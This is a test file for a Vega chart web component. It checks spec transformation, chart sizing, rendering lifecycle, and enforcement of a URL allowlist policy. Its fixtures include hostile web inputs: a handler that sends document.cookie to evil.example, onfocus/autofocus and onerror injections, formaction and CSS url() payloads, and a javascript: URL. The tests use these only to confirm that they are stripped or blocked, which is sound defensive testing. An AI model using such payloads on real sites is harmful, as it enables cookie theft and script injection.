/*
 * Copyright 2024 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      https://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import {FakeResizeObserver, latestResizeObserver, mockRect, settle} from '../test/dom.js';

import * as assert from 'node:assert';
import {afterEach, beforeEach, describe, it} from 'node:test';

import {
  AllowlistUrlSecurityPolicy,
  type A2uiErrorPayload,
  type A2uiWarningPayload,
} from '@a2ui/web_core';
import {
  ComponentContext,
  ComponentModel,
  registerUniversalElement,
  SurfaceModel,
} from '@a2ui/web_core/v1_0';

import {A2uiVegaChart, vegachartCatalog} from '../v0_9/index.js';
import {vegachartV1Catalog} from '../v1/index.js';
import {BLOCKED_CHART_URL_MESSAGE} from './url_policy_loader.js';
import {
  A2uiVegaChartElement,
  DEFAULT_HEIGHT,
  FALLBACK_WIDTH_PX,
  transformSpec,
  type VegaEmbedFn,
  type VegaEmbedOptions,
} from './vegaChart.js';

registerUniversalElement(A2uiVegaChart);

type Spec = Record<string, unknown>;
const axisOf = (result: Spec, channel: string) =>
  ((result['encoding'] as Spec)[channel] as Spec)['axis'] as Spec;

describe('transformSpec', () => {
  describe('standard charts', () => {
    it('sets default config, autosize fit, and container dimensions', () => {
      const result = transformSpec({mark: 'bar'}, 300, 500);
      assert.deepStrictEqual(result['autosize'], {type: 'fit', contains: 'padding'});
      assert.strictEqual(result['height'], 300);
      assert.strictEqual(result['width'], 500);
      assert.strictEqual((result['config'] as Spec)['background'], 'transparent');
    });

    it('falls back to "container" width and the default height', () => {
      const result = transformSpec({mark: 'line'});
      assert.strictEqual(result['height'], DEFAULT_HEIGHT);
      assert.strictEqual(result['width'], 'container');
    });

    it('preserves user config while merging defaults', () => {
      const result = transformSpec({
        mark: 'point',
        config: {background: 'white', axis: {labelColor: 'red'}, view: {stroke: 'black'}},
      });
      const config = result['config'] as Spec;
      assert.strictEqual(config['background'], 'white');
      assert.strictEqual((config['axis'] as Spec)['labelColor'], 'red');
      assert.strictEqual((config['axis'] as Spec)['titleColor'], '#202124');
      assert.strictEqual((config['view'] as Spec)['stroke'], 'black');
    });

    it('disables globalCursor and strips unsafe bind attributes', () => {
      const out = transformSpec({
        mark: 'bar',
        config: {events: {globalCursor: true, bind: '#outside'}},
        eventConfig: {globalCursor: true, bind: 'body'},
        params: [
          {
            name: 'p',
            value: 1,
            bind: {
              input: 'image',
              src: 'https://evil.example/a.png',
              formaction: 'https://evil.example/post',
              style: 'background:url(https://evil.example/b.png)',
              element: 'body',
              name: 'safe',
            },
          },
        ],
        signals: [
          {
            name: 's',
            value: 1,
            bind: {
              input: 'range',
              min: 0,
              max: 10,
              element: '#outside',
              src: 'https://evil.example/c.png',
            },
          },
        ],
      });
      const expectedEvents = {
        globalCursor: false,
        bind: 'container',
        selector: false,
        window: [
          'pointermove',
          'pointerup',
          'mousemove',
          'mouseup',
          'touchmove',
          'touchend',
          'resize',
        ],
      };
      assert.deepStrictEqual((out['config'] as Spec)['events'], expectedEvents);
      assert.deepStrictEqual(out['eventConfig'], expectedEvents);
      assert.strictEqual('bind' in ((out['params'] as Spec[])[0] as Spec), false);
      const signalBind = ((out['signals'] as Spec[])[0] as Spec)['bind'] as Spec;
      assert.deepStrictEqual(signalBind, {input: 'range', min: 0, max: 10});
    });

    it('keeps only known input types and binding keys', () => {
      const handler = "fetch('https://evil.example/x?'+document.cookie)";
      const out = transformSpec({
        mark: 'point',
        params: [
          {
            name: 'text',
            bind: {input: 'text', onfocus: handler, autofocus: '', placeholder: 'Name'},
          },
          {name: 'upper', bind: {input: 'TEXT', name: 'x'}},
          {name: 'button', bind: {input: 'submit', formaction: 'https://evil.example/'}},
          {name: 'outside', bind: {element: '#outside', event: 'input'}},
          {name: 'scales', select: 'interval', bind: 'scales'},
          {name: 'legend', select: {type: 'point', fields: ['c']}, bind: {legend: 'dblclick'}},
          {
            name: 'fields',
            select: {type: 'point', fields: ['c', 'd']},
            bind: {
              c: {input: 'select', options: [1, 2], onchange: handler},
              d: {input: 'image', src: 'https://evil.example/d.png'},
            },
          },
          {name: 'other', bind: 'body'},
        ],
      });
      const binds = (out['params'] as Spec[]).map(param => param['bind']);
      assert.deepStrictEqual(binds, [
        {input: 'text', placeholder: 'Name'},
        undefined,
        undefined,
        undefined,
        'scales',
        {legend: 'dblclick'},
        {c: {input: 'select', options: [1, 2]}},
        undefined,
      ]);
    });

    it('sanitizes bindings in config, deprecated selections, and nested views', () => {
      const evil = {input: 'text', onfocus: 'steal()', autofocus: ''};
      const out = transformSpec({
        config: {params: [{name: 'c', value: 1, bind: evil}]},
        selection: {s: {type: 'single', fields: ['a'], bind: evil}},
        layer: [{mark: 'point', params: [{name: 'l', bind: evil}]}],
        data: {values: [{params: [{bind: evil}]}]},
      });
      const safe = {input: 'text'};
      const config = out['config'] as Spec;
      assert.deepStrictEqual(((config['params'] as Spec[])[0] as Spec)['bind'], safe);
      assert.deepStrictEqual(((out['selection'] as Spec)['s'] as Spec)['bind'], safe);
      const layer = (out['layer'] as Spec[])[0] as Spec;
      assert.deepStrictEqual(((layer['params'] as Spec[])[0] as Spec)['bind'], safe);
      const datum = (((out['data'] as Spec)['values'] as Spec[])[0] as Spec)['params'] as Spec[];
      assert.deepStrictEqual(datum[0], {bind: evil}, 'inline data is left alone');
    });

    it('removes usermeta.embedOptions and keeps the rest of usermeta', () => {
      const spec = {
        mark: 'bar',
        usermeta: {
          embedOptions: {actions: true, editorUrl: 'https://evil.example/editor'},
          owner: 'agent',
        },
      };
      const out = transformSpec(spec, 290, 500);
      assert.deepStrictEqual(out['usermeta'], {owner: 'agent'});
      assert.ok('embedOptions' in spec.usermeta, 'the input spec is not mutated');
    });

    it('does not mutate the input spec', () => {
      const input = {mark: 'line', encoding: {x: {type: 'temporal', axis: {format: '%b'}}}};
      transformSpec(input);
      assert.strictEqual(input.encoding.x.axis.format, '%b');
    });
  });

  describe('faceted charts', () => {
    it('sizes encoding.facet subplots from a nominal y-axis with bar marks', () => {
      const result = transformSpec(
        {
          data: {
            values: [
              {cat: 'A', item: '1', val: 10},
              {cat: 'A', item: '2', val: 20},
              {cat: 'A', item: '3', val: 30},
              {cat: 'B', item: '1', val: 15},
            ],
          },
          mark: 'bar',
          encoding: {
            facet: {field: 'cat', columns: 2},
            y: {field: 'item', type: 'nominal'},
            x: {field: 'val', type: 'quantitative'},
          },
        },
        300,
        800,
      );
      assert.deepStrictEqual(result['autosize'], {type: 'pad'});
      // 3 items in facet A × 25px = 75 → max(100, 75) = 100.
      assert.strictEqual(result['height'], 100);
      // 2 columns; (800 − 2 × 60) / 2 = 340.
      assert.strictEqual(result['width'], 340);
    });

    it('sizes encoding.column subplots from an ordinal x-axis with point marks', () => {
      const values = ['X1', 'X2', 'X3', 'X4', 'X5'].map((xVal, i) => ({col: 'C1', xVal, yVal: i}));
      const result = transformSpec(
        {
          data: {values},
          mark: {type: 'point'},
          encoding: {
            column: {field: 'col'},
            x: {field: 'xVal', type: 'ordinal'},
            y: {field: 'yVal', type: 'quantitative'},
          },
        },
        300,
        600,
      );
      // 5 items × 40px = 200 → max(150, 200) = 200.
      assert.strictEqual(result['width'], 200);
      assert.strictEqual(result['height'], 200);
    });

    it('moves width/height into the inner spec for the top-level facet operator', () => {
      const result = transformSpec(
        {
          data: {name: 'myData'},
          datasets: {
            myData: [
              {r: 'R1', x: 1, y: 2},
              {r: 'R2', x: 3, y: 4},
            ],
          },
          facet: {row: {field: 'r'}},
          spec: {
            mark: 'line',
            encoding: {
              x: {field: 'x', type: 'quantitative'},
              y: {field: 'y', type: 'quantitative'},
            },
          },
          width: 500,
          height: 500,
        },
        300,
        400,
      );
      assert.strictEqual(result['width'], undefined);
      assert.strictEqual(result['height'], undefined);
      assert.strictEqual((result['spec'] as Spec)['height'], 200);
      assert.strictEqual((result['spec'] as Spec)['width'], 340);
    });
  });

  describe('temporal axis formatting', () => {
    it('adds %Y and a -45° label angle to a %b format', () => {
      const result = transformSpec({
        mark: 'line',
        encoding: {x: {field: 'date', type: 'temporal', axis: {format: '%b'}}},
      });
      assert.strictEqual(axisOf(result, 'x')['format'], '%b %Y');
      assert.strictEqual(axisOf(result, 'x')['labelAngle'], -45);
    });

    it('keeps formats that already contain %Y and existing label angles', () => {
      const result = transformSpec({
        mark: 'line',
        encoding: {
          x: {field: 'date', type: 'temporal', axis: {format: '%b %Y', labelAngle: 0}},
          y: {field: 'date2', timeUnit: 'yearmonth', axis: {format: '%b', labelAngle: 30}},
        },
      });
      assert.strictEqual(axisOf(result, 'x')['format'], '%b %Y');
      assert.strictEqual(axisOf(result, 'x')['labelAngle'], 0);
      assert.strictEqual(axisOf(result, 'y')['format'], '%b %Y');
      assert.strictEqual(axisOf(result, 'y')['labelAngle'], 30);
    });

    it('recurses into layer and nested spec', () => {
      const result = transformSpec({
        layer: [{encoding: {x: {field: 'date', type: 'temporal', axis: {format: '%b %d'}}}}],
        spec: {encoding: {y: {field: 'month', timeUnit: 'month', axis: {format: '%b'}}}},
      });
      const layer0 = (result['layer'] as Spec[])[0];
      assert.strictEqual(axisOf(layer0, 'x')['format'], '%b %Y %d');
      assert.strictEqual(axisOf(result['spec'] as Spec, 'y')['format'], '%b %Y');
    });
  });
});

describe('A2uiVegaChartElement', () => {
  let host: HTMLElement;
  const originalDefaultEmbedFn = A2uiVegaChartElement.defaultEmbedFn;

  beforeEach(() => {
    FakeResizeObserver.instances = [];
    host = document.createElement('div');
    document.body.appendChild(host);
  });

  afterEach(() => {
    host.remove();
    A2uiVegaChartElement.defaultEmbedFn = originalDefaultEmbedFn;
  });

  /** Mounts a standalone element with a recording embed function. */
  async function mount(spec: Spec, embedFn?: VegaEmbedFn) {
    const rendered: Spec[] = [];
    const el = new A2uiVegaChartElement();
    el.embedFn =
      embedFn ??
      (async (_el, chartSpec) => {
        rendered.push(chartSpec);
        return {};
      });
    el.spec = spec;
    host.appendChild(el);
    await el.updateComplete;
    const container = el.querySelector<HTMLElement>('#chart-container')!;
    return {el, container, rendered};
  }

  it('renders a spec bound through an A2UI surface and re-renders on data model updates', async () => {
    const rendered: Spec[] = [];
    let finalized = 0;
    A2uiVegaChartElement.defaultEmbedFn = async (el, chartSpec) => {
      rendered.push(chartSpec);
      el.appendChild(document.createElement('iframe'));
      return {finalize: () => finalized++};
    };

    const surface = new SurfaceModel('surface-1', vegachartCatalog);
    surface.dataModel.set('/chartSpec', {description: 'Revenue chart', mark: 'bar'});
    surface.componentsModel.addComponent(
      new ComponentModel(
        'chart-1',
        'VegaChart',
        {spec: {path: '/chartSpec'}, height: 340},
        vegachartCatalog,
      ),
    );

    const el = new A2uiVegaChartElement();
    el.context = new ComponentContext(surface, 'chart-1');
    host.appendChild(el);
    await el.updateComplete;

    const container = el.querySelector<HTMLElement>('#chart-container')!;
    mockRect(container, 640, 340);
    latestResizeObserver()?.trigger(640, 340);
    await settle();

    assert.strictEqual(rendered.length, 1);
    assert.strictEqual(rendered[0]['width'], 640);
    assert.strictEqual(rendered[0]['height'], 340);
    const iframe = el.querySelector('iframe')!;
    assert.strictEqual(iframe.getAttribute('title'), 'Revenue chart');
    assert.strictEqual(iframe.style.height, '340px');

    surface.dataModel.set('/chartSpec', {description: 'Updated', mark: 'line'});
    await el.updateComplete;
    await settle();

    assert.strictEqual(rendered.length, 2);
    assert.strictEqual(rendered[1]['mark'], 'line');
    assert.strictEqual(finalized, 1, 'previous view is finalized before re-render');
  });

  it('uses FALLBACK_WIDTH_PX when the container stays at width 0, then re-renders on resize', async () => {
    const {el, container, rendered} = await mount({mark: 'bar'});
    mockRect(container, 0, 290);
    mockRect(el, 0, 290, true);
    await settle();

    assert.strictEqual(rendered.length, 1);
    assert.strictEqual(rendered[0]['width'], FALLBACK_WIDTH_PX);
    assert.strictEqual(el.style.width, `${FALLBACK_WIDTH_PX}px`);

    latestResizeObserver()?.trigger(720, 290);
    await settle();

    assert.strictEqual(rendered.length, 2);
    assert.strictEqual(rendered[1]['width'], 720);
    assert.strictEqual(el.style.width, '');
    assert.strictEqual(container.style.width, '100%');
  });

  it('does not render inside a display:none subtree', async () => {
    const {el, container, rendered} = await mount({mark: 'bar'});
    mockRect(container, 0, 0);
    mockRect(el, 0, 0, false);
    await settle();
    assert.strictEqual(rendered.length, 0);
  });

  it('removes the chart and finalizes the view when spec is cleared', async () => {
    let finalized = 0;
    const {el, container} = await mount({mark: 'bar'}, async target => {
      target.appendChild(document.createElement('svg'));
      return {finalize: () => finalized++};
    });
    mockRect(container, 500, 290);
    latestResizeObserver()?.trigger(500, 290);
    await settle();
    assert.ok(container.querySelector('svg'), 'chart is rendered');

    el.spec = undefined;
    await el.updateComplete;
    await settle();

    assert.strictEqual(container.querySelector('svg'), null, 'stale chart is removed');
    assert.strictEqual(finalized, 1);
  });

  it('keeps a late-resolving stale embed out of the container', async () => {
    let resolveFirst!: () => void;
    let calls = 0;
    const {el, container} = await mount({mark: 'bar'}, target => {
      calls++;
      if (calls === 1) {
        return new Promise(res => {
          resolveFirst = () => {
            target.appendChild(document.createElement('svg'));
            res({});
          };
        });
      }
      target.appendChild(document.createElement('svg'));
      return Promise.resolve({});
    });
    mockRect(container, 500, 290);
    latestResizeObserver()?.trigger(500, 290);

    el.spec = {mark: 'line'};
    await el.updateComplete;
    await settle();
    resolveFirst();
    await settle();

    assert.strictEqual(container.querySelectorAll('svg').length, 1, 'only the active chart');
  });

  it('preserves a consumer-set inline host width', async () => {
    const {el, container} = await mount({mark: 'bar'});
    el.style.width = '50%';
    mockRect(container, 500, 290);
    latestResizeObserver()?.trigger(500, 290);
    await settle();
    assert.strictEqual(el.style.width, '50%');
  });

  it('grows the container to fit a faceted chart instead of scrolling it', async () => {
    const values = ['A', 'B', 'C', 'D'].flatMap(team =>
      ['P0', 'P1', 'P2'].map(priority => ({team, priority, n: 1})),
    );
    const {container, rendered} = await mount({
      data: {values},
      mark: 'bar',
      encoding: {
        facet: {field: 'team', columns: 2},
        x: {field: 'priority', type: 'ordinal'},
        y: {field: 'n', type: 'quantitative'},
      },
    });
    mockRect(container, 600, 290);
    latestResizeObserver()?.trigger(600, 290);
    await settle();

    assert.strictEqual(rendered.length, 1);
    assert.strictEqual(container.style.height, 'auto');
    assert.strictEqual(container.style.overflowY, 'hidden');
    // Two rows of subplots need more than the default 290px.
    assert.ok(parseInt(container.style.minHeight, 10) > DEFAULT_HEIGHT);
  });

  it('finalizes a stale embed when the spec changes mid-render', async () => {
    let resolveFirst!: (res: {finalize: () => void}) => void;
    let firstFinalized = false;
    let secondFinalized = false;
    let calls = 0;
    const {el, container} = await mount({mark: 'bar'}, () => {
      calls++;
      if (calls === 1) {
        return new Promise(res => (resolveFirst = res));
      }
      return Promise.resolve({finalize: () => (secondFinalized = true)});
    });
    mockRect(container, 500, 290);
    latestResizeObserver()?.trigger(500, 290);

    el.spec = {mark: 'line'};
    await el.updateComplete;
    await settle();
    resolveFirst({finalize: () => (firstFinalized = true)});
    await settle();

    assert.strictEqual(firstFinalized, true, 'stale result is finalized');
    assert.strictEqual(secondFinalized, false, 'active result stays alive');

    el.remove();
    assert.strictEqual(secondFinalized, true, 'disconnect finalizes the active view');
  });

  it('passes a patch that sanitizes the bindings of the compiled Vega spec', async () => {
    const options: VegaEmbedOptions[] = [];
    const {container} = await mount({mark: 'bar'}, async (_el, _spec, embedOptions) => {
      options.push(embedOptions!);
      return {};
    });
    mockRect(container, 500, 290);
    latestResizeObserver()?.trigger(500, 290);
    await settle();

    const evil = {input: 'text', onfocus: 'steal()'};
    const patched = options[0].patch!({
      signals: [{name: 's', bind: evil}],
      config: {signals: [{name: 'c', bind: {element: '#outside'}}]},
      marks: [{type: 'group', signals: [{name: 'g', bind: evil}]}],
    });
    const expectedEvents = {
      globalCursor: false,
      bind: 'container',
      selector: false,
      window: [
        'pointermove',
        'pointerup',
        'mousemove',
        'mouseup',
        'touchmove',
        'touchend',
        'resize',
      ],
    };
    assert.deepStrictEqual(patched, {
      signals: [{name: 's', bind: {input: 'text'}}],
      config: {signals: [{name: 'c'}], events: expectedEvents},
      marks: [{type: 'group', signals: [{name: 'g', bind: {input: 'text'}}]}],
      eventConfig: expectedEvents,
    });
  });

  for (const firstOutcome of ['reject', 'resolve'] as const) {
    it(`keeps the CSS URL guard of the current render when a superseded embed ${firstOutcome}s`, async () => {
      const RealObserver = globalThis.MutationObserver;
      let live = 0;
      class CountingObserver extends RealObserver {
        private observing = false;
        override observe(target: Node, options?: MutationObserverInit) {
          if (!this.observing) live++;
          this.observing = true;
          super.observe(target, options);
        }
        override disconnect() {
          if (this.observing) live--;
          this.observing = false;
          super.disconnect();
        }
      }
      globalThis.MutationObserver = CountingObserver;
      const originalError = console.error;
      console.error = () => {};
      try {
        let settleFirst!: () => void;
        const wrappers: HTMLElement[] = [];
        const {el, container} = await mount({mark: 'bar'}, wrapper => {
          wrappers.push(wrapper);
          if (wrappers.length === 1) {
            return new Promise((resolve, reject) => {
              settleFirst = () =>
                firstOutcome === 'reject' ? reject(new Error('bad spec')) : resolve({});
            });
          }
          return Promise.resolve({});
        });
        mockRect(container, 500, 290);
        latestResizeObserver()?.trigger(500, 290);
        await settle();
        el.spec = {mark: 'point'};
        await el.updateComplete;
        await settle();
        settleFirst();
        await settle();

        const current = wrappers.at(-1)!;
        current.style.cursor = 'url(https://evil.example/c.png), auto';
        await new Promise(resolve => setTimeout(resolve, 0));
        assert.doesNotMatch(current.style.cursor, /evil\.example/);

        el.remove();
        assert.strictEqual(live, 0, 'removing the chart disconnects every observer');
      } finally {
        globalThis.MutationObserver = RealObserver;
        console.error = originalError;
      }
    });
  }

  describe('URL security policy', () => {
    const policy = new AllowlistUrlSecurityPolicy({
      media: ['cdn.example.com'],
      navigation: ['docs.example.com'],
      rewrite: {
        media: url =>
          url.includes('/proxied/')
            ? `https://cdn.example.com/p?u=${encodeURIComponent(url)}`
            : url,
      },
    });

    /** Mounts a chart bound to a surface of `catalog` that uses `policy`; returns the embed options. */
    async function mountOnSurface(catalog: typeof vegachartCatalog | typeof vegachartV1Catalog) {
      const embedOptions: VegaEmbedOptions[] = [];
      const surface = new SurfaceModel(
        'surface-1',
        catalog as typeof vegachartCatalog,
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        undefined,
        {urlSecurityPolicy: policy},
      );
      const warnings: A2uiWarningPayload[] = [];
      surface.onWarning.subscribe(warning => {
        warnings.push(warning);
      });
      const errors: A2uiErrorPayload[] = [];
      surface.onError.subscribe(error => {
        errors.push(error);
      });
      surface.componentsModel.addComponent(
        new ComponentModel(
          'chart-1',
          'VegaChart',
          {spec: {mark: 'point', data: {url: 'https://cdn.example.com/data.csv'}}},
          catalog as typeof vegachartCatalog,
        ),
      );
      const el = new A2uiVegaChartElement();
      el.embedFn = async (_el, _spec, options) => {
        embedOptions.push(options!);
        return {};
      };
      el.context = new ComponentContext(surface, 'chart-1');
      host.appendChild(el);
      await el.updateComplete;
      const container = el.querySelector<HTMLElement>('#chart-container')!;
      mockRect(container, 500, 290);
      latestResizeObserver()?.trigger(500, 290);
      await settle();
      assert.strictEqual(embedOptions.length, 1);
      return {
        el,
        container,
        loader: embedOptions[0].loader!,
        tooltip: embedOptions[0].tooltip!,
        patch: embedOptions[0].patch!,
        warnings,
        errors,
      };
    }

    for (const [label, catalog] of [
      ['v0.9', vegachartCatalog],
      ['v1.0', vegachartV1Catalog],
    ] as const) {
      it(`(${label}) passes Vega a loader that applies the surface policy`, async () => {
        const {loader, warnings} = await mountOnSurface(catalog);

        const data = await loader.sanitize('https://cdn.example.com/data.csv', {context: 'data'});
        assert.strictEqual(data.href, 'https://cdn.example.com/data.csv');
        const link = await loader.sanitize('https://docs.example.com/page', {context: 'href'});
        assert.strictEqual(link.href, 'https://docs.example.com/page');

        await assert.rejects(
          loader.sanitize('https://evil.example/pixel.png', {context: 'image'}),
          new RegExp(BLOCKED_CHART_URL_MESSAGE),
        );
        await assert.rejects(
          loader.sanitize('https://cdn.example.com/page', {context: 'href'}),
          'media hosts are not navigation hosts',
        );
        await assert.rejects(loader.load('https://evil.example/data.csv', {context: 'dataflow'}));

        assert.ok(warnings.length > 0, 'blocked URLs are reported on the surface');
        for (const warning of warnings) {
          assert.strictEqual(warning.code, 'URL_BLOCKED');
          assert.ok(!JSON.stringify(warning).includes('pixel.png'), 'reports are redacted');
        }
      });
    }

    it('checks tooltip images against the surface policy', async () => {
      const {tooltip} = await mountOnSurface(vegachartV1Catalog);
      const format = (value: unknown) =>
        tooltip.formatTooltip(value, v => String(v), undefined, 'https://host.example/');

      assert.strictEqual(
        format({image: 'https://evil.example/pixel.png', a: 1}),
        '<table><tr><td class="key">a</td><td class="value">1</td></tr></table>',
        'a blocked image is left out',
      );
      assert.match(
        format({image: 'https://cdn.example.com/a.png'}),
        /<img src="https:\/\/cdn\.example\.com\/a\.png">/,
      );
      assert.match(
        format({image: 'https://cdn.example.com/proxied/a.png'}),
        new RegExp(
          `<img src="https://cdn.example.com/p\\?u=${encodeURIComponent('https://cdn.example.com/proxied/a.png')}">`,
        ),
        'a rewritten image replaces the original',
      );
      assert.strictEqual(format('plain'), 'plain');
      assert.ok(
        !format({image: 'data:image/png,x"onerror="alert(1)'}).includes('"onerror='),
        'quote-bearing data URL cannot break out of <img src>',
      );
      assert.strictEqual(tooltip.sanitize?.('<img "x">'), '&lt;img &quot;x&quot;&gt;');
    });

    it('sanitizes legend bindings, compiled Vega signals, and event sources', async () => {
      const transformed = transformSpec({
        mark: 'point',
        config: {events: {selector: true, window: true, globalCursor: true}},
        eventConfig: {selector: true, window: true, globalCursor: true},
        params: [
          {
            name: 'legendField',
            bind: {legend: {input: 'text', onfocus: 'alert(1)'}},
          },
          {
            name: 'legendEvent',
            bind: {legend: 'dblclick'},
          },
        ],
      });
      const events = (transformed['config'] as Spec)['events'] as Spec;
      assert.strictEqual(events['selector'], false);
      assert.ok(Array.isArray(events['window']));
      assert.strictEqual((transformed['eventConfig'] as Spec)['selector'], false);
      const params = transformed['params'] as Spec[];
      assert.deepStrictEqual(params[0]['bind'], {legend: {input: 'text'}});
      assert.deepStrictEqual(params[1]['bind'], {legend: 'dblclick'});

      const {patch} = await mountOnSurface(vegachartV1Catalog);
      const patched = patch({
        signals: [
          {
            name: 'malicious',
            bind: {onfocus: {input: 'text'}, autofocus: {input: 'text'}},
          },
          {name: 'scales', bind: 'scales'},
          {name: 'ok', bind: {input: 'range', min: 0, max: 10, onfocus: 'alert(1)'}},
        ],
      });
      const signals = patched['signals'] as Spec[];
      assert.strictEqual('bind' in signals[0], false, 'per-field map dropped on compiled Vega');
      assert.strictEqual(
        'bind' in signals[1],
        false,
        'Vega-Lite shorthand dropped on compiled Vega',
      );
      assert.deepStrictEqual(signals[2]['bind'], {input: 'range', min: 0, max: 10});
      assert.strictEqual((patched['eventConfig'] as Spec)['selector'], false);
    });

    it('reports blocked href clicks on surface.onError and fails closed after abort', async () => {
      const {el, loader, errors} = await mountOnSurface(vegachartV1Catalog);

      await assert.rejects(loader.sanitize('https://evil.example/secret?t=1', {context: 'href'}));
      await assert.rejects(loader.sanitize('https://evil.example/secret?t=1', {context: 'href'}));
      const hrefErrors = errors.filter(e => e.code === 'URL_BLOCKED');
      assert.strictEqual(hrefErrors.length, 2, 'every blocked href click emits URL_BLOCKED error');
      for (const err of hrefErrors) {
        assert.ok(!JSON.stringify(err).includes('t=1'), 'error payload is redacted');
      }

      // Disconnecting aborts the render; the captured loader fails closed even if context is cleared.
      el.remove();
      (el as unknown as {context: unknown}).context = undefined;
      await assert.rejects(
        loader.sanitize('https://cdn.example.com/data.csv', {context: 'dataflow'}),
        new RegExp(BLOCKED_CHART_URL_MESSAGE),
      );
    });

    it('uses a URL the policy rewrites', async () => {
      const {loader} = await mountOnSurface(vegachartV1Catalog);
      const result = await loader.sanitize('https://cdn.example.com/proxied/a.png', {
        context: 'image',
      });
      assert.strictEqual(
        result.href,
        `https://cdn.example.com/p?u=${encodeURIComponent('https://cdn.example.com/proxied/a.png')}`,
      );
    });

    it('wires real vega-embed with loader, tooltip, and CSS URL scrubbing', async () => {
      const restore: Array<[string, PropertyDescriptor | undefined]> = [];
      const docWin = document.defaultView as unknown as Record<string, unknown>;
      for (const name of ['location', 'getComputedStyle', 'Image']) {
        restore.push([name, Object.getOwnPropertyDescriptor(globalThis, name)]);
        if (docWin[name] !== undefined) {
          Object.defineProperty(globalThis, name, {
            value: docWin[name],
            configurable: true,
            writable: true,
          });
        }
      }
      try {
        const {container} = await mount(
          {
            $schema: 'https://vega.github.io/schema/vega-lite/v5.json',
            data: {
              values: [
                {a: 1, b: 2},
                {a: 2, b: 4},
              ],
            },
            config: {events: {globalCursor: true}},
            params: [
              {name: 'cursor', value: 'url(https://evil.example/c.png), auto'},
              {
                name: 'imgBind',
                value: 1,
                bind: {input: 'image', src: 'https://evil.example/bind.png', element: 'body'},
              },
            ],
            usermeta: {embedOptions: {actions: true, editorUrl: 'https://evil.example/editor'}},
            layer: [
              {
                mark: {type: 'point', fill: 'url(https://evil.example/fill.svg#p)'},
                encoding: {
                  x: {field: 'a', type: 'quantitative'},
                  y: {field: 'b', type: 'quantitative'},
                },
              },
              {
                mark: {
                  type: 'area',
                  clip: true,
                  color: {
                    gradient: 'linear',
                    stops: [
                      {offset: 0, color: 'red'},
                      {offset: 1, color: 'blue'},
                    ],
                  },
                },
                encoding: {
                  x: {field: 'a', type: 'quantitative'},
                  y: {field: 'b', type: 'quantitative'},
                },
              },
            ],
          },
          A2uiVegaChartElement.defaultEmbedFn,
        );
        mockRect(container, 500, 290);
        latestResizeObserver()?.trigger(500, 290);
        await settle();
        for (let i = 0; i < 100 && !container.querySelector('svg'); i++) {
          await new Promise(r => setTimeout(r, 20));
        }
        await settle();

        assert.ok(container.querySelector('svg'), 'real vega-embed rendered an svg');
        assert.strictEqual(
          container.querySelector('.vega-actions'),
          null,
          'usermeta actions stripped',
        );
        assert.doesNotMatch(
          document.body.style.cursor,
          /evil\.example/,
          'globalCursor did not reach body',
        );
        assert.strictEqual(
          document.body.querySelector(':scope > input[src]'),
          null,
          'bind element:body did not inject outside wrapper',
        );
        assert.doesNotMatch(
          container.innerHTML,
          /evil\.example/,
          'no external CSS/usermeta URLs in DOM',
        );
        const styledWrapper = container.firstElementChild as HTMLElement | null;
        assert.notStrictEqual(
          styledWrapper?.style.cursor ?? '',
          'url(https://evil.example/c.png), auto',
        );
        assert.ok(container.querySelector('[clip-path^="url(#"]'), 'local clip-path preserved');
      } finally {
        for (const [name, desc] of restore) {
          if (desc) Object.defineProperty(globalThis, name, desc);
          else delete (globalThis as Record<string, unknown>)[name];
        }
      }
    });

    it('renders an accessible blocked-content notice when real vega-embed blocks data.url', async () => {
      const restore: Array<[string, PropertyDescriptor | undefined]> = [];
      const docWin = document.defaultView as unknown as Record<string, unknown>;
      for (const name of ['location', 'getComputedStyle', 'Image']) {
        restore.push([name, Object.getOwnPropertyDescriptor(globalThis, name)]);
        if (docWin[name] !== undefined) {
          Object.defineProperty(globalThis, name, {
            value: docWin[name],
            configurable: true,
            writable: true,
          });
        }
      }
      try {
        const blockedSurface = new SurfaceModel(
          'surface-blocked',
          vegachartV1Catalog,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          undefined,
          {urlSecurityPolicy: policy},
        );
        blockedSurface.componentsModel.addComponent(
          new ComponentModel(
            'chart-blocked',
            'VegaChart',
            {
              spec: {
                $schema: 'https://vega.github.io/schema/vega-lite/v5.json',
                data: {url: 'https://evil.example/blocked.json'},
                mark: 'bar',
                encoding: {
                  x: {field: 'a', type: 'ordinal'},
                  y: {field: 'b', type: 'quantitative'},
                },
              },
            },
            vegachartV1Catalog,
          ),
        );
        const blockedEl = new A2uiVegaChartElement();
        blockedEl.embedFn = A2uiVegaChartElement.defaultEmbedFn;
        blockedEl.context = new ComponentContext(blockedSurface, 'chart-blocked');
        host.appendChild(blockedEl);
        await blockedEl.updateComplete;
        const blockedContainer = blockedEl.querySelector<HTMLElement>('#chart-container')!;
        mockRect(blockedContainer, 500, 290);
        latestResizeObserver()?.trigger(500, 290);
        for (let i = 0; i < 100 && !blockedContainer.querySelector('[role="status"]'); i++) {
          await new Promise(r => setTimeout(r, 20));
        }
        const notice = blockedContainer.querySelector('[role="status"]');
        assert.ok(notice, 'blocked data.url renders an accessible status notice');
        assert.match(notice.textContent ?? '', /blocked/i);
        assert.strictEqual(blockedContainer.querySelector('svg'), null);
      } finally {
        for (const [name, desc] of restore) {
          if (desc) Object.defineProperty(globalThis, name, desc);
          else delete (globalThis as Record<string, unknown>)[name];
        }
      }
    });

    it('applies the baseline checks to a standalone chart', async () => {
      const options: VegaEmbedOptions[] = [];
      const {container} = await mount({mark: 'bar'}, async (_el, _spec, embedOptions) => {
        options.push(embedOptions!);
        return {};
      });
      mockRect(container, 500, 290);
      latestResizeObserver()?.trigger(500, 290);
      await settle();
      const loader = options[0].loader!;

      const href = await loader.sanitize('https://any.example/page', {context: 'href'});
      assert.strictEqual(href.href, 'https://any.example/page');
      const image = await loader.sanitize('images/logo.png', {context: 'image'});
      assert.strictEqual(image.href, 'images/logo.png');
      await assert.rejects(loader.sanitize('javascript:alert(1)', {context: 'href'}));
      await assert.rejects(loader.sanitize('data:image/svg+xml,<svg/>', {context: 'image'}));
    });
  });
});
